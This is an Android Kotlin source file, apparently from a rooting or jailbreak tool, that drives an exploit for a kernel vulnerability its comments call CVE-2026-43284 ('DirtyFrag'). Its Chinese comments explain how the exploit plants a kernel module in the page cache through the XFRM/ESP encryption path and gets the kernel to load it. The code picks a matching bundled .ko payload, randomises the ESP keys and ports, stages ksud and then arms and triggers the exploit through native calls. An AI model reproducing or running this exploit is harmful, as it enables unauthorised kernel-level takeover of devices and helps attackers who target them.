package com.senseisu.ssu.ui.sensei

import android.content.Context
import com.senseisu.ssu.jb.DfrNative
import java.io.File
import java.security.SecureRandom

/**
 * CVE-2026-43284（DirtyFrag）执行器。
 *
 * 这条链覆盖 5.10 ~ 6.18，是目前内核范围最广的一个。原理是把 LKM
 * 通过 XFRM/ESP 加密路径写进 page cache，再让内核去加载它——没有竞态，
 * 一次性成功，比 UAF 那三条链稳。
 *
 * 载荷按 KMI 分（8 个 .ko），先挑匹配的那个，再把加密参数随机化后装填。
 */
object DirtyFrag {

    private const val ASSET = "jailbreak/cve43284/lkm"

    data class Result(
        val kmi: String,
        val armed: Boolean,
        val triggered: Boolean,
        val detail: String,
    )

    /** 当前设备能用哪份 LKM */
    fun matchKmi(ctx: Context): String? = runCatching {
        if (!DfrNative.available()) return null
        val kmi = DfrNative.kmi().trim()
        if (kmi.isBlank()) return null
        val name = "dfr_lkm-$kmi.ko"
        val present = ctx.assets.list(ASSET)?.contains(name) == true
        if (present) kmi else null
    }.getOrNull()

    fun available(ctx: Context): Boolean = matchKmi(ctx) != null

    /**
     * 执行。
     *
     * 需要 shell 或 root 域——ESP 路由表不是普通应用能碰的。
     */
    fun run(ctx: Context, onLog: (String) -> Unit): Result {
        if (!DfrNative.available()) {
            onLog("[fail] JNI 库未加载（架构不匹配或文件缺失）")
            return Result("", false, false, "lib-missing")
        }
        val kmi = matchKmi(ctx)
        if (kmi == null) {
            val cur = runCatching { DfrNative.kmi() }.getOrDefault("?")
            onLog("[fail] 没有匹配 $cur 的 LKM")
            onLog("       内置: ${ctx.assets.list(ASSET)?.joinToString(", ") ?: "无"}")
            return Result(cur, false, false, "no-lkm")
        }
        onLog("KMI = $kmi")

        // 1) 探测
        val probe = runCatching { DfrNative.pinProbe(null) }.getOrDefault("")
        if (probe.isNotBlank()) onLog("[probe] ${probe.take(300)}")

        // 2) 读 LKM
        val ko = runCatching {
            ctx.assets.open("$ASSET/dfr_lkm-$kmi.ko").use { it.readBytes() }
        }.getOrNull()
        if (ko == null || ko.isEmpty()) {
            onLog("[fail] LKM 读取失败")
            return Result(kmi, false, false, "lkm-read")
        }
        onLog("LKM ${ko.size} 字节")

        // 3) 随机化 ESP 参数
        val rnd = SecureRandom()
        val spi = 0x100 + rnd.nextInt(0xFE00)
        val encapPort = 1024 + rnd.nextInt(64000)
        var senderPort = 1024 + rnd.nextInt(64000)
        while (senderPort == encapPort) senderPort = 1024 + rnd.nextInt(64000)
        val aes = ByteArray(32).also { rnd.nextBytes(it) }
        val hmac = ByteArray(32).also { rnd.nextBytes(it) }
        onLog("ESP spi=0x${spi.toString(16)} encap=$encapPort sender=$senderPort")

        // 4) 装填
        val ksud = runCatching { DfrNative.ksudStageMemfd(null) }.getOrDefault("")
        if (ksud.isNotBlank()) onLog("ksud 已入内存: $ksud")

        val armed = runCatching {
            DfrNative.arm(kmi, ko, spi, encapPort, senderPort, aes, hmac, ksud.ifBlank { null })
        }.getOrElse { e ->
            onLog("[fail] arm 异常：${e.message}")
            return Result(kmi, false, false, "arm-exception")
        }
        if (armed.isNotBlank()) onLog("[arm] ${armed.take(300)}")

        // 5) 触发
        DfrNative.setAllowShell(true)
        val trig = runCatching { DfrNative.trigger() }.getOrDefault("")
        if (trig.isNotBlank()) onLog("[trigger] ${trig.take(300)}")

        // 6) 收尾
        val fin = runCatching { DfrNative.finish(false) }.getOrDefault("")
        if (fin.isNotBlank()) onLog("[finish] ${fin.take(300)}")

        val ok = !armed.contains("fail", ignoreCase = true)
        return Result(kmi, ok, true, fin.take(80))
    }
}
